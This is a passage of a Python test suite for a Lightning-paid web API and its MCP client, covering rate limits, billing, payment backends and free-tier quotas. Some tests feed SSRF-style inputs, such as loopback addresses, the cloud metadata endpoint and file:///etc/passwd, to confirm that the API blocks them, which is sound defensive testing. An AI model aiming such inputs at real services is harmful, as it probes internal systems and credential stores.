        fallback = client.get("/v1/topup", headers={"CF-Connecting-IP": "niet-een-ip", "X-Forwarded-For": "198.51.100.7, 10.0.0.1"})
        assert fallback.status_code == 200


def test_rate_limit_ignores_spoofed_headers_when_proxy_headers_are_not_trusted(tmp_path: Path) -> None:
    settings = make_settings(tmp_path, rate_limit_requests=2, trust_proxy_headers=False)
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor())
    with TestClient(app) as client:
        assert client.get("/v1/topup", headers={"CF-Connecting-IP": "203.0.113.1"}).status_code == 200
        assert client.get("/v1/topup", headers={"CF-Connecting-IP": "203.0.113.2"}).status_code == 200
        blocked = client.get("/v1/topup", headers={"CF-Connecting-IP": "203.0.113.3", "X-Forwarded-For": "203.0.113.4"})
        assert blocked.status_code == 429


def test_max_payload_size_is_one_mebibyte(tmp_path: Path) -> None:
    settings = make_settings(tmp_path)
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor())
    base = b'{"url":"https://example.com/article"}'
    with TestClient(app) as client:
        over_limit = base + b" " * (1_048_577 - len(base))
        response = client.post("/v1/clean-markdown", content=over_limit, headers={"Content-Type": "application/json"})
        assert response.status_code == 413
        assert _strip_agent_fields(response.json()) == {
            "error": "payload_too_large",
            "message": "Request body exceeds the maximum size of 1048576 bytes.",
            "max_bytes": 1048576,
        }
        assert app.state.store.total_sats == 0

        challenge = request_challenge(client, "/v1/clean-markdown", {"url": "https://example.com/article"})
        exact_limit = base + b" " * (1_048_576 - len(base))
        assert len(exact_limit) == 1_048_576
        allowed = client.post(
            "/v1/clean-markdown",
            content=exact_limit,
            headers={"Content-Type": "application/json", **auth_headers(challenge)},
        )
        assert allowed.status_code == 200, allowed.text
        assert allowed.headers["x-l402-paid-sats"] == "10"

        too_large_after = base + b" " * (1_048_577 - len(base))
        blocked = client.post(
            "/v1/clean-markdown",
            content=too_large_after,
            headers={"Content-Type": "application/json"},
        )
        assert blocked.status_code == 413
        assert app.state.store.total_sats == 10


def test_ssrf_checks_block_private_targets_at_the_api_boundary(tmp_path: Path) -> None:
    settings = make_settings(tmp_path, rate_limit_requests=1000)
    app = make_app(settings)  # real SafeFetcher and real DnsSslAuditor
    with TestClient(app) as client:
        for url, expected_status, expected_error in (
            ("http://127.0.0.1/secret", 403, "ssrf_blocked"),
            ("http://localhost/", 403, "ssrf_blocked"),
            ("http://[::1]/", 403, "ssrf_blocked"),
            ("http://192.168.1.1/", 403, "ssrf_blocked"),
            ("http://169.254.169.254/latest/meta-data/", 403, "ssrf_blocked"),
            ("http://example.com:8080/", 403, "ssrf_blocked"),
            ("file:///etc/passwd", 400, "invalid_url"),
        ):
            response = client.post("/v1/clean-markdown", json={"url": url})
            assert response.status_code == expected_status, (url, response.text)
            assert response.json()["error"] == expected_error

        for domain, expected_status, expected_error in (
            ("foo.local", 403, "ssrf_blocked"),
            ("localhost", 403, "ssrf_blocked"),
            ("127.0.0.1", 400, "invalid_domain"),
            ("https://example.com", 400, "invalid_domain"),
        ):
            response = client.post("/v1/dns-ssl-audit", json={"domain": domain})
            assert response.status_code == expected_status, (domain, response.text)
            assert response.json()["error"] == expected_error


def test_validation_errors_are_machine_readable_and_do_not_leak_large_inputs(tmp_path: Path) -> None:
    settings = make_settings(tmp_path, rate_limit_requests=1000)
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor())
    with TestClient(app) as client:
        for body, expected_type, expected_loc in (
            ({"url": 123}, "string_type", ["body", "url"]),
            ({"url": "https://example.com", "extra": 1}, "extra_forbidden", ["body", "extra"]),
            ({}, "missing", ["body", "url"]),
        ):
            response = client.post("/v1/clean-markdown", json=body)
            assert response.status_code == 422
            data = response.json()
            assert data["error"] == "validation_error"
            assert data["details"][0]["type"] == expected_type
            assert data["details"][0]["loc"] == expected_loc

        huge_url = "https://example.com/" + "a" * 3000
        response = client.post("/v1/clean-markdown", json={"url": huge_url})
        assert response.status_code == 422
        assert "a" * 300 not in response.text
        assert response.json()["details"][0]["type"] == "string_too_long"

        challenge = request_challenge(client, "/v1/clean-markdown", {"url": "https://example.com/article"})
        malformed = client.post(
            "/v1/clean-markdown",
            content=b"{not-json",
            headers={"Content-Type": "application/json", **auth_headers(challenge)},
        )
        assert malformed.status_code == 422
        assert malformed.json()["error"] == "validation_error"


def test_unknown_routes_methods_and_trailing_slash(tmp_path: Path) -> None:
    settings = make_settings(tmp_path, rate_limit_requests=1000)
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor())
    with TestClient(app) as client:
        not_found = client.get("/v1/unknown")
        assert not_found.status_code == 404
        assert not_found.json()["error"] == "not_found"

        wrong_method = client.get("/v1/clean-markdown")
        assert wrong_method.status_code == 405
        assert wrong_method.json()["error"] == "method_not_allowed"
        assert wrong_method.headers.get("allow") == "POST"

        trailing = client.post("/v1/clean-markdown/", json={"url": "https://example.com/a"}, follow_redirects=False)
        assert trailing.status_code == 404
        assert "location" not in trailing.headers
        assert app.state.store.total_sats == 0


def test_unexpected_errors_return_generic_json_500_without_leaking_details(
    tmp_path: Path, caplog: pytest.LogCaptureFixture
) -> None:
    settings = make_settings(tmp_path)
    app = make_app(
        settings,
        fetcher=FakeFetcher(error=RuntimeError("secret-internal-detail")),
        auditor=FakeAuditor(),
    )
    payload = {"url": "https://example.com/article"}
    with caplog.at_level(logging.ERROR, logger="app.main"):
        with TestClient(app, raise_server_exceptions=False) as client:
            challenge = request_challenge(client, "/v1/clean-markdown", payload)
            response = client.post("/v1/clean-markdown", json=payload, headers=auth_headers(challenge))
    assert response.status_code == 500
    error_body = response.json()
    assert set(error_body) == {"error", "request_id"}
    assert error_body["error"] == "internal_error"
    assert len(error_body["request_id"]) == 12 and all(c in "0123456789abcdef" for c in error_body["request_id"])
    assert "secret-internal-detail" not in response.text
    assert "Traceback" not in response.text
    assert response.headers["x-content-type-options"] == "nosniff"
    assert response.headers["x-frame-options"] == "DENY"
    assert response.headers["referrer-policy"] == "no-referrer"
    assert "geolocation=()" in response.headers["permissions-policy"]
    assert response.headers["cache-control"] == "no-store"
    # Fair billing: a 500 response leaves the single-use token unspent and books nothing.
    assert app.state.store.total_sats == 0
    assert app.state.store.payment_count == 0
    assert "Unhandled error" in caplog.text and "while processing POST /v1/clean-markdown" in caplog.text
    assert error_body["request_id"] in caplog.text


def test_invalid_input_with_valid_token_keeps_token_unused_and_books_no_revenue(tmp_path: Path) -> None:
    settings = make_settings(tmp_path, rate_limit_requests=1000)
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor())
    with TestClient(app) as client:
        payload_ok = {"url": "https://example.com/article"}
        # Invalid input is rejected before any challenge or invoice is created.
        no_auth = client.post("/v1/clean-markdown", json={"url": 123})
        assert no_auth.status_code == 422
        assert no_auth.json()["error"] == "validation_error"
        assert db_rows(tmp_path, "SELECT * FROM challenges") == []

        challenge = request_challenge(client, "/v1/clean-markdown", payload_ok)
        headers = auth_headers(challenge)

        schema_error = client.post("/v1/clean-markdown", json={"url": 123}, headers=headers)
        assert schema_error.status_code == 422
        assert schema_error.json()["error"] == "validation_error"
        assert schema_error.json()["details"][0]["type"] == "string_type"
        assert schema_error.json()["details"][0]["loc"] == ["body", "url"]
        assert "x-l402-paid-sats" not in schema_error.headers
        assert schema_error.headers["cache-control"] == "no-store"

        blocked = client.post("/v1/clean-markdown", json={"url": "http://127.0.0.1/secret"}, headers=headers)
        assert blocked.status_code == 403 and blocked.json()["error"] == "ssrf_blocked"
        invalid = client.post("/v1/clean-markdown", json={"url": "ftp://example.com/x"}, headers=headers)
        assert invalid.status_code == 400 and invalid.json()["error"] == "invalid_url"
        malformed = client.post(
            "/v1/clean-markdown", content=b"{not-json", headers={"Content-Type": "application/json", **headers}
        )
        assert malformed.status_code == 422 and malformed.json()["error"] == "validation_error"

        # None of the rejected requests redeemed the token or booked revenue.
        assert app.state.store.total_sats == 0
        assert app.state.store.payment_count == 0

        # The same token still works with corrected input, and is single-use afterwards.
        ok = client.post("/v1/clean-markdown", json=payload_ok, headers=headers)
        assert ok.status_code == 200, ok.text
        assert ok.headers["x-l402-paid-sats"] == "10"
        assert app.state.store.total_sats == 10
        assert app.state.store.payment_count == 1
        again = client.post("/v1/clean-markdown", json=payload_ok, headers=headers)
        assert again.status_code == 401 and _strip_agent_fields(again.json()) == UNAUTHORIZED_BODY
        assert app.state.store.total_sats == 10

        # Domain validation happens before redemption as well.
        domain_challenge = request_challenge(client, "/v1/dns-ssl-audit", {"domain": "example.com"})
        domain_headers = auth_headers(domain_challenge)
        bad_domain = client.post(
            "/v1/dns-ssl-audit", json={"domain": "https://example.com"}, headers=domain_headers
        )
        assert bad_domain.status_code == 400 and bad_domain.json()["error"] == "invalid_domain"
        assert app.state.store.total_sats == 10
        good_domain = client.post("/v1/dns-ssl-audit", json={"domain": "example.com"}, headers=domain_headers)
        assert good_domain.status_code == 200 and good_domain.headers["x-l402-paid-sats"] == "15"
        assert app.state.store.total_sats == 25


# ---------------------------------------------------------------------------
# Lightning backend adapters
# ---------------------------------------------------------------------------


async def test_demo_backend_uses_fixed_preimage_and_hash() -> None:
    backend = DemoBackend(TEST_PREIMAGE)
    invoice = await backend.create_invoice(amount_sats=10, memo="test", expiry_seconds=600)
    assert invoice.payment_hash == TEST_PAYMENT_HASH
    assert invoice.invoice.startswith("demo-invoice-10sats-")
    status = await backend.get_payment_status(TEST_PAYMENT_HASH)
    assert status == PaymentStatus(paid=True, preimage=TEST_PREIMAGE)
    assert (await backend.get_payment_status("ab" * 32)).paid is False
    assert backend.provider_name == "demo"
    await backend.close()


async def test_lnbits_backend_requests_and_errors() -> None:
    seen: list[dict[str, Any]] = []
    state = {"paid": True, "fail": False}

    def handler(request: httpx.Request) -> httpx.Response:
        seen.append(
            {
                "method": request.method,
                "url": str(request.url),
                "api_key": request.headers.get("X-Api-Key"),
                "json": json.loads(request.content) if request.content else None,
            }
        )
        if state["fail"]:
            return httpx.Response(500, json={"detail": "boom"})
        if request.method == "POST":
            return httpx.Response(201, json={"payment_hash": TEST_PAYMENT_HASH, "payment_request": "lnbc10n1testinvoice"})
        return httpx.Response(
            200,
            json={"paid": state["paid"], "preimage": TEST_PREIMAGE if state["paid"] else None},
        )

    client = httpx.AsyncClient(transport=httpx.MockTransport(handler))
    backend = LnbitsBackend("https://lnbits.example.test/", "test-invoice-key", client=client)
    try:
        invoice = await backend.create_invoice(amount_sats=10, memo="Clean Markdown", expiry_seconds=600)
        assert invoice.payment_hash == TEST_PAYMENT_HASH
        assert invoice.invoice == "lnbc10n1testinvoice"
        assert seen[0] == {
            "method": "POST",
            "url": "https://lnbits.example.test/api/v1/payments",
            "api_key": "test-invoice-key",
            "json": {"out": False, "amount": 10, "memo": "Clean Markdown", "expiry": 600},
        }
        paid = await backend.get_payment_status(TEST_PAYMENT_HASH)
        assert paid == PaymentStatus(paid=True, preimage=TEST_PREIMAGE)
        assert seen[1]["method"] == "GET"
        assert seen[1]["url"] == f"https://lnbits.example.test/api/v1/payments/{TEST_PAYMENT_HASH}"
        assert seen[1]["api_key"] == "test-invoice-key"

        state["paid"] = False
        unpaid = await backend.get_payment_status(TEST_PAYMENT_HASH)
        assert unpaid == PaymentStatus(paid=False, preimage=None)

        state["fail"] = True
        with pytest.raises(LightningError):
            await backend.create_invoice(amount_sats=10, memo="x", expiry_seconds=600)
        with pytest.raises(LightningError):
            await backend.get_payment_status(TEST_PAYMENT_HASH)
    finally:
        await client.aclose()


async def test_alby_nwc_backend_adapter_maps_requests_and_responses() -> None:
    class FakeExpiry:
        def as_secs(self) -> int:
            return 1_800_000_600

    class FakeClient:
        def __init__(self) -> None:
            self.shutdown_called = False

        async def shutdown(self) -> None:
            self.shutdown_called = True

    class FakeNwc:
        def __init__(self) -> None:
            self.invoice_requests: list[Any] = []
            self.lookup_requests: list[Any] = []
            self.state_name = "SETTLED"
            self.fail = False
            self._client = FakeClient()

        async def make_invoice(self, request: Any) -> Any:
            self.invoice_requests.append(request)
            if self.fail:
                raise RuntimeError("relay offline")
            return SimpleNamespace(payment_hash=TEST_PAYMENT_HASH, invoice="lnbc10n1nwc", expires_at=FakeExpiry())

        async def lookup_invoice(self, request: Any) -> Any:
            self.lookup_requests.append(request)
            if self.fail:
                raise RuntimeError("relay offline")
            return SimpleNamespace(state=SimpleNamespace(name=self.state_name), preimage=TEST_PREIMAGE if self.state_name == "SETTLED" else None)

        def client(self) -> FakeClient:
            return self._client

    class FakeUri:
        @staticmethod
        def parse(uri: str) -> tuple[str, str]:
            return ("parsed-uri", uri)

    class FakeBuilder:
        def __init__(self, uri: Any) -> None:
            self.uri = uri
            self.nwc = FakeNwc()

        def build(self) -> FakeNwc:
            return self.nwc

    last_builder: list[FakeBuilder] = []

    def build_builder(uri: Any) -> FakeBuilder:
        builder = FakeBuilder(uri)
        last_builder.append(builder)
        return builder

    class FakeSdk:
        NostrWalletConnectUri = FakeUri
        NostrWalletConnectBuilder = staticmethod(build_builder)
        MakeInvoiceRequest = staticmethod(lambda **kwargs: SimpleNamespace(**kwargs))
        LookupInvoiceRequest = staticmethod(lambda **kwargs: SimpleNamespace(**kwargs))

    backend = AlbyNwcBackend("nostr+walletconnect://dummy", sdk=FakeSdk)
    invoice = await backend.create_invoice(amount_sats=10, memo="Clean Markdown", expiry_seconds=600)
    nwc = last_builder[-1].nwc
    assert last_builder[-1].uri == ("parsed-uri", "nostr+walletconnect://dummy")
    assert invoice.payment_hash == TEST_PAYMENT_HASH
    assert invoice.invoice == "lnbc10n1nwc"
    assert invoice.expires_at == 1_800_000_600
    request = nwc.invoice_requests[0]
    assert request.amount == 10_000  # millisatoshis
    assert request.description == "Clean Markdown"
    assert request.description_hash is None
    assert request.expiry == 600

    paid = await backend.get_payment_status(TEST_PAYMENT_HASH)
    assert paid == PaymentStatus(paid=True, preimage=TEST_PREIMAGE)
    assert nwc.lookup_requests[0].payment_hash == TEST_PAYMENT_HASH
    assert nwc.lookup_requests[0].invoice is None

    nwc.state_name = "PENDING"
    assert (await backend.get_payment_status(TEST_PAYMENT_HASH)).paid is False

    nwc.fail = True
    with pytest.raises(LightningError):
        await backend.create_invoice(amount_sats=1, memo="x", expiry_seconds=60)
    with pytest.raises(LightningError):
        await backend.get_payment_status(TEST_PAYMENT_HASH)

    await backend.close()
    assert nwc._client.shutdown_called is True


# ---------------------------------------------------------------------------
# MCP server and L402 client
# ---------------------------------------------------------------------------


async def test_mcp_client_handles_demo_402_flow_against_the_api(tmp_path: Path) -> None:
    settings = make_settings(tmp_path)
    app = make_app(settings, fetcher=FakeFetcher(html=SAMPLE_ARTICLE_HTML), auditor=FakeAuditor())
    transport = httpx.ASGITransport(app=app)
    client = mcp_server.L402Client(base_url=PUBLIC_BASE, transport=transport, demo_preimage="", nwc_url="", max_price_sats=100)

    def unwrap(result: dict[str, Any]) -> dict[str, Any]:
        assert result["content_trust"] == "untrusted"
        assert result["content_trust_marker"] == "[UNTRUSTED EXTERNAL CONTENT]"
        assert "untrusted_content" in result
        return result["untrusted_content"]

    clean = unwrap(await client.post_paid("/v1/clean-markdown", {"url": "https://example.com/article"}))
    assert clean["title"] == "Paginatitel - Voorbeeldsite"
    assert "# Grote kop" in clean["markdown"]
    assert app.state.store.total_sats == 10

    metadata = unwrap(await client.post_paid("/v1/extract-metadata", {"url": "https://example.com/article"}))
    assert metadata["title"] == "Paginatitel - Voorbeeldsite"
    assert isinstance(metadata["external_links"], list)
    assert app.state.store.total_sats == 15

    audit = unwrap(await client.post_paid("/v1/dns-ssl-audit", {"domain": "example.com"}))
    assert audit["score"] == 100
    assert app.state.store.total_sats == 30
    assert app.state.store.payment_count == 3
    assert len(db_rows(tmp_path, "SELECT * FROM payments")) == 3


async def test_mcp_real_payment_requires_wallet_honors_cap_and_uses_payer() -> None:
    def real_challenge_transport(*, retry_reason: str | None = None) -> httpx.MockTransport:
        def handler(request: httpx.Request) -> httpx.Response:
            if "authorization" not in request.headers:
                return httpx.Response(
                    402,
                    json={
                        "error": "payment_required",
                        "reason": "missing_authorization",
                        "macaroon": "MACAROON",
                        "invoice": INVOICE_15,
                        "price_sats": 15,
                        "demo_mode": False,
                    },
                    headers={"WWW-Authenticate": f'L402 macaroon="MACAROON", invoice="{INVOICE_15}"'},
                )
            if retry_reason is not None:
                return httpx.Response(402, json={"error": "payment_required", "reason": retry_reason})
            assert request.headers["authorization"] == f"L402 MACAROON:{TEST_PREIMAGE}"
            return httpx.Response(200, json={"ok": True})

        return httpx.MockTransport(handler)

    no_wallet = mcp_server.L402Client(
        base_url="https://api.example.test",
        transport=real_challenge_transport(),
        demo_preimage="",
        nwc_url="",
        max_price_sats=100,
    )
    with pytest.raises(mcp_server.PaymentRequiredError) as exc_info:
        await no_wallet.post_paid("/v1/dns-ssl-audit", {"domain": "example.com"})
    message = str(exc_info.value)
    assert "no wallet configured" in message
    assert INVOICE_15 in message
    assert "15 sats" in message

    capped = mcp_server.L402Client(
        base_url="https://api.example.test",
        transport=real_challenge_transport(),
        demo_preimage="",
        nwc_url="",
        max_price_sats=10,
    )
    with pytest.raises(mcp_server.PaymentRequiredError) as exc_info:
        await capped.post_paid("/v1/dns-ssl-audit", {"domain": "example.com"})
    assert "above L402_MCP_MAX_PRICE_SATS=10" in str(exc_info.value)

    paid_invoices: list[str] = []

    async def fake_payer(invoice: str) -> str:
        paid_invoices.append(invoice)
        return TEST_PREIMAGE

    payer_client = mcp_server.L402Client(
        base_url="https://api.example.test",
        transport=real_challenge_transport(),
        demo_preimage="",
        nwc_url="",
        max_price_sats=100,
        invoice_payer=fake_payer,
    )
    assert await payer_client.post_paid("/v1/dns-ssl-audit", {"domain": "example.com"}) == {"ok": True}
    assert paid_invoices == [INVOICE_15]

    already_used = mcp_server.L402Client(
        base_url="https://api.example.test",
        transport=real_challenge_transport(retry_reason="token_already_used"),
        demo_preimage="",
        nwc_url="",
        max_price_sats=100,
        invoice_payer=fake_payer,
    )
    with pytest.raises(mcp_server.PaymentRequiredError) as exc_info:
        await already_used.post_paid("/v1/dns-ssl-audit", {"domain": "example.com"})
    assert "token_already_used" in str(exc_info.value)


async def test_mcp_client_rejects_invalid_input_before_contacting_the_api() -> None:
    requests: list[httpx.Request] = []

    def handler(request: httpx.Request) -> httpx.Response:
        requests.append(request)
        return httpx.Response(500, json={"error": "should_not_be_called"})

    client = mcp_server.L402Client(
        base_url="https://api.example.test",
        transport=httpx.MockTransport(handler),
        demo_preimage="",
        nwc_url="",
        max_price_sats=100,
    )
    for path, payload in (
        ("/v1/clean-markdown", {"url": 123}),
        ("/v1/clean-markdown", {"url": "https://example.com", "extra": 1}),
        ("/v1/clean-markdown", {"url": "ftp://example.com/x"}),
        ("/v1/clean-markdown", {"url": "http://127.0.0.1/secret"}),
        ("/v1/extract-metadata", {"url": "http://localhost/"}),
        ("/v1/dns-ssl-audit", {"domain": "https://example.com"}),
        ("/v1/dns-ssl-audit", {"domain": "localhost"}),
        ("/v1/web-search", {"query": "x" * 201}),
        ("/v1/web-search", {"query": "ok", "max_results": 11}),
        ("/v1/web-search", {"query": "bad\x00query"}),
        ("/v1/web-search", {"query": "ok", "max_results": 0}),
        ("/v1/render-extract", {"url": "https://example.com", "selectors": {"x": "div["}}),
        ("/v1/render-extract", {"url": "http://169.254.169.254/"}),
        ("/v1/render-extract", {"url": "https://example.com", "selectors": {"k": 3}}),
        ("/v1/render-extract", {"url": "https://example.com", "selectors": {f"s{i}": "div" for i in range(21)}}),
        ("/v1/extract-metadata?debug=1", {"url": "ftp://example.com/x"}),
        ("/v1/extract-metadata/../web-search", {"query": ""}),
    ):
        with pytest.raises(mcp_server.InvalidInputError):
            await client.post_paid(path, payload)
    assert requests == []


async def test_mcp_tools_surface_actionable_errors_to_the_agent() -> None:
    from mcp.server.mcpserver.exceptions import ToolError

    with pytest.raises(ToolError) as exc_info:
        await mcp_server.clean_markdown("ftp://example.com/x")
    assert "before any payment" in str(exc_info.value)
    assert "invalid_url" in str(exc_info.value)

    with pytest.raises(ToolError) as exc_info:
        await mcp_server.dns_ssl_audit("127.0.0.1")
    assert "before any payment" in str(exc_info.value)
    assert "invalid_domain" in str(exc_info.value)


async def test_mcp_server_exposes_five_tools_with_prices() -> None:
    tools = await mcp_server.mcp.list_tools()
    by_name = {tool.name: tool for tool in tools}
    assert set(by_name) == {
        "agent_reputation",
        "batch_markdown",
        "check_balance",
        "clean_markdown",
        "dns_ssl_audit",
        "escrow_create",
        "escrow_submit",
        "escrow_verify",
        "extract_metadata",
        "fix_contribute",
        "fix_lookup",
        "pdf_to_markdown",
        "render_extract",
        "screenshot_pdf",
        "site_report",
        "structured_extract",
        "semantic_diff",
        "diff_monitor",
        "llms_audit",
        "verify_receipt",
        "vault_delete",
        "vault_get",
        "vault_put",
        "web_search",
        "webhook_box",
        "webhook_inspect",
        "workflow",
        "table_extract",
    }
    assert by_name["check_balance"].input_schema["properties"] == {}
    assert by_name["check_balance"].input_schema.get("required", []) == []
    assert "free" in by_name["check_balance"].description.lower()
    assert "L402_PREPAID_TOKEN" in by_name["check_balance"].description
    assert "L402_MACAROON" in by_name["check_balance"].description
    assert "L402_MCP_AUTHORIZATION" in by_name["check_balance"].description
    assert by_name["clean_markdown"].input_schema["required"] == ["url"]
    assert by_name["extract_metadata"].input_schema["required"] == ["url"]
    assert by_name["render_extract"].input_schema["required"] == ["url"]
    assert by_name["web_search"].input_schema["required"] == ["query"]
    assert by_name["dns_ssl_audit"].input_schema["required"] == ["domain"]
    assert "10 sats" in by_name["clean_markdown"].description
    assert "5 sats" in by_name["extract_metadata"].description
    assert "35 sats" in by_name["render_extract"].description
    assert "20 sats" in by_name["web_search"].description
    assert "15 sats" in by_name["dns_ssl_audit"].description

# ---------------------------------------------------------------------------
# Level 1.1 helpers and fixtures
# ---------------------------------------------------------------------------

JS_RENDERED_HTML = """<!doctype html>
<html lang="en">
<head>
  <title>Rendered Shop</title>
  <meta property="og:title" content="Rendered OG">
  <meta property="og:type" content="product">
  <link rel="canonical" href="/shop">
  <script type="application/ld+json">{"@type":"Product","name":"Widget"}</script>
</head>
<body>
  <main>
    <h1>Rendered heading</h1>
    <p>Loaded by JavaScript after hydration with extra words.</p>
    <span class="price">€19.99</span>
    <h2 class="title">Alpha</h2>
    <h2 class="title">Beta</h2>
    <a href="https://other.test/x">Other site</a>
  </main>
</body>
</html>
"""

DDG_HTML = """<html><body>
<div class="result result--ad"><a class="result__a" href="https://duckduckgo.com/y.js?ad_domain=ads.test">Ad result</a><div class="result__snippet">Buy now</div></div>
<div class="result results_links"><h2><a class="result__a" href="//duckduckgo.com/l/?uddg=https%3A%2F%2Fexample.com%2Falpha%3Fx%3D1&amp;rut=abc">Alpha Result</a></h2><a class="result__snippet" href="#">Alpha <b>snippet</b> text</a></div>
<div class="result results_links"><h2><a class="result__a" href="//duckduckgo.com/l/?uddg=https%3A%2F%2Fexample.com%2Falpha%3Fx%3D1">Alpha Duplicate</a></h2><div class="result__snippet">Dup</div></div>
<div class="result results_links"><h2><a class="result__a" href="https://duckduckgo.com/l/?uddg=http%3A%2F%2F127.0.0.1%2Fsecret">Local Admin</a></h2><div class="result__snippet">Should drop</div></div>
<div class="result results_links"><h2><a class="result__a" href="https://duckduckgo.com/l/?uddg=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F">Metadata</a></h2><div class="result__snippet">Drop</div></div>
<div class="result results_links"><h2><a class="result__a" href="file:///etc/passwd">File scheme</a></h2><div class="result__snippet">Drop</div></div>
<div class="result results_links"><h2><a class="result__a" href="//duckduckgo.com/l/?uddg=https%3A%2F%2Fexample.org%2Fbeta">Beta Result</a></h2><div class="result__snippet">Beta snippet</div></div>
<div class="result results_links"><h2><a class="result__a" href="//duckduckgo.com/l/?uddg=https%3A%2F%2Fexample.net%2Fgamma%3Fa%3D1%26b%3D2">Gamma</a></h2><div class="result__snippet">Gamma snippet</div></div>
</body></html>
"""

DDG_LITE_HTML = """<html><body><table>
<tr><td><a class="result-link" href="//duckduckgo.com/l/?uddg=https%3A%2F%2Flite.example%2Fone">Lite One</a></td></tr>
<tr><td class="result-snippet">Lite one snippet</td></tr>
<tr><td><a class="result-link" href="https://duckduckgo.com/l/?uddg=http%3A%2F%2F10.0.0.5%2Ftwo">Local Two</a></td></tr>
<tr><td class="result-snippet">Should drop</td></tr>
<tr><td><a class="result-link" href="//duckduckgo.com/l/?uddg=https%3A%2F%2Flite.example%2Fthree">Lite Three</a></td></tr>
<tr><td class="result-snippet">Lite three snippet</td></tr>
</table></body></html>
"""


class FakeRenderer:
    def __init__(
        self,
        *,
        html: str = JS_RENDERED_HTML,
        final_url: str | None = None,
        error: Exception | None = None,
        delay: float = 0.0,
        status_code: int = 200,
    ) -> None:
        self.html = html
        self.final_url = final_url
        self.error = error
        self.delay = delay
        self.status_code = status_code
        self.calls: list[tuple[str, Any]] = []
        self.closed = False

    async def render(self, url: str, selectors: dict[str, Any] | None = None) -> RenderedPage:
        self.calls.append((url, selectors))
        if self.delay:
            await asyncio.sleep(self.delay)
        if self.error is not None:
            raise self.error
        structured = extract_structured_data(self.html, selectors) if selectors else None
        return RenderedPage(
            requested_url=url.strip(),
            url=self.final_url or url.strip(),
            status_code=self.status_code,
            html=self.html,
            structured=structured,
            render_time_ms=42,
        )

    async def screenshot(self, url: str, fmt: str = "png", full_page: bool = False) -> ScreenshotResult:
        self.calls.append(("screenshot", url, fmt, full_page))
        if self.error is not None:
            raise self.error
        final_url = self.final_url or url.strip()
        if fmt == "pdf":
            content = b"%PDF-1.4\nfake-pdf-screenshot\n%%EOF\n"
            height = 0
        else:
            content = b"\x89PNG\r\n\x1a\n" + b"fake-png-screenshot"
            height = 1200
        return ScreenshotResult(
            requested_url=url.strip(),
            url=final_url,
            status_code=200,
            format=fmt,
            full_page=bool(full_page),
            height_px=height,
            render_time_ms=37,
            content=content,
        )

    async def close(self) -> None:
        self.closed = True


class SlowFetcher(FakeFetcher):
    def __init__(self, *, delay: float = 0.05, **kwargs: Any) -> None:
        super().__init__(**kwargs)
        self.delay = delay

    async def fetch(self, url: str, *, require_html: bool = True) -> FetchedPage:
        await asyncio.sleep(self.delay)
        return await super().fetch(url, require_html=require_html)


class RoutingFetcher(FakeFetcher):
    """Return DuckDuckGo HTML for search URLs and the sample article for everything else."""

    async def fetch(self, url: str, *, require_html: bool = True) -> FetchedPage:
        if "duckduckgo.com" in url:
            self.calls.append({"url": url, "require_html": require_html})
            return FetchedPage(
                requested_url=url,
                url=url,
                status_code=200,
                content_type="text/html",
                text=DDG_HTML,
                size_bytes=len(DDG_HTML),
            )
        return await super().fetch(url, require_html=require_html)


def make_resolver(mapping: dict[str, list[str]], *, mutable: dict[str, list[str]] | None = None) -> SafeResolver:
    table = mutable if mutable is not None else mapping

    def resolve(host: str, port: int) -> list[str]:
        return list(table.get(host.lower(), []))

    return SafeResolver(resolve_fn=resolve, timeout=1.0)


def make_macaroon(
    identifier: str,
    caveats: dict[str, str],
    *,
    key: str = TEST_SECRET,
    extra: list[str] | None = None,
    demo_mode: bool = True,
) -> str:
    from app.l402 import derive_macaroon_key

    signing_key = derive_macaroon_key(key, demo_mode)
    macaroon = Macaroon(location=PUBLIC_BASE, identifier=identifier, key=signing_key)
    for name, value in caveats.items():
        macaroon.add_first_party_caveat(f"{name}={value}")
    for item in extra or []:
        macaroon.add_first_party_caveat(item)
    return macaroon.serialize()


# ---------------------------------------------------------------------------
# Free tier (5 calls per 24 hours)
# ---------------------------------------------------------------------------


def test_free_tier_five_calls_then_402_headers_and_persistence(tmp_path: Path) -> None:
    settings = make_free_settings(tmp_path)
    fetcher = FakeFetcher()
    app = make_app(settings, fetcher=fetcher, auditor=FakeAuditor())
    payload = {"url": "https://example.com/article"}
    with TestClient(app) as client:
        for index in range(5):
            response = client.post("/v1/clean-markdown", json=payload)
            assert response.status_code == 200, response.text
            assert response.headers["x-free-calls-remaining"] == str(4 - index)
            assert response.headers["x-free-calls-limit"] == "5"
            assert int(response.headers["x-free-calls-reset"]) >= 1
            assert "x-l402-paid-sats" not in response.headers
            assert response.headers["cache-control"] == "no-store"
        sixth = client.post("/v1/clean-markdown", json=payload)
        assert sixth.status_code == 402, sixth.text
        assert sixth.json()["reason"] == "duplicate_target_cooldown"
        assert sixth.json()["price_sats"] == 10
        assert sixth.json()["demo_preimage"] == TEST_PREIMAGE
        assert sixth.headers["x-free-calls-remaining"] == "0"
        assert int(sixth.headers["x-free-calls-reset"]) >= 1
        assert sixth.headers["www-authenticate"].startswith("L402 macaroon=\"")
        exhausted = client.post("/v1/clean-markdown", json={"url": "https://example.com/other"})
        assert exhausted.status_code == 402
        assert exhausted.json()["reason"] == "free_tier_exhausted"
        assert len(fetcher.calls) == 5
        assert app.state.store.total_sats == 0
        assert app.state.store.payment_count == 0
        rows = db_rows(tmp_path, "SELECT status, COUNT(*) AS n FROM free_calls GROUP BY status")
        assert rows == [{"status": "used", "n": 5}]

    # A new worker process on the same database keeps the used quota.
    app2 = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor())
    with TestClient(app2) as client:
        blocked = client.post("/v1/clean-markdown", json={"url": "https://example.com/other"})
        assert blocked.status_code == 402
        assert blocked.json()["reason"] == "free_tier_exhausted"


def test_free_tier_invalid_input_is_free_and_accepted_failures_consume_calls(tmp_path: Path) -> None:
    settings = make_free_settings(tmp_path)
    fetcher = FakeFetcher()
    app = make_app(settings, fetcher=fetcher, auditor=FakeAuditor())
    payload = {"url": "https://example.com/article"}
    with TestClient(app) as client:
        assert client.post("/v1/clean-markdown", json={"url": 123}).status_code == 422
        assert app.state.store.free_quota("testclient").remaining == 5
        assert client.post("/v1/clean-markdown", json={"url": "http://127.0.0.1/"}).status_code == 403
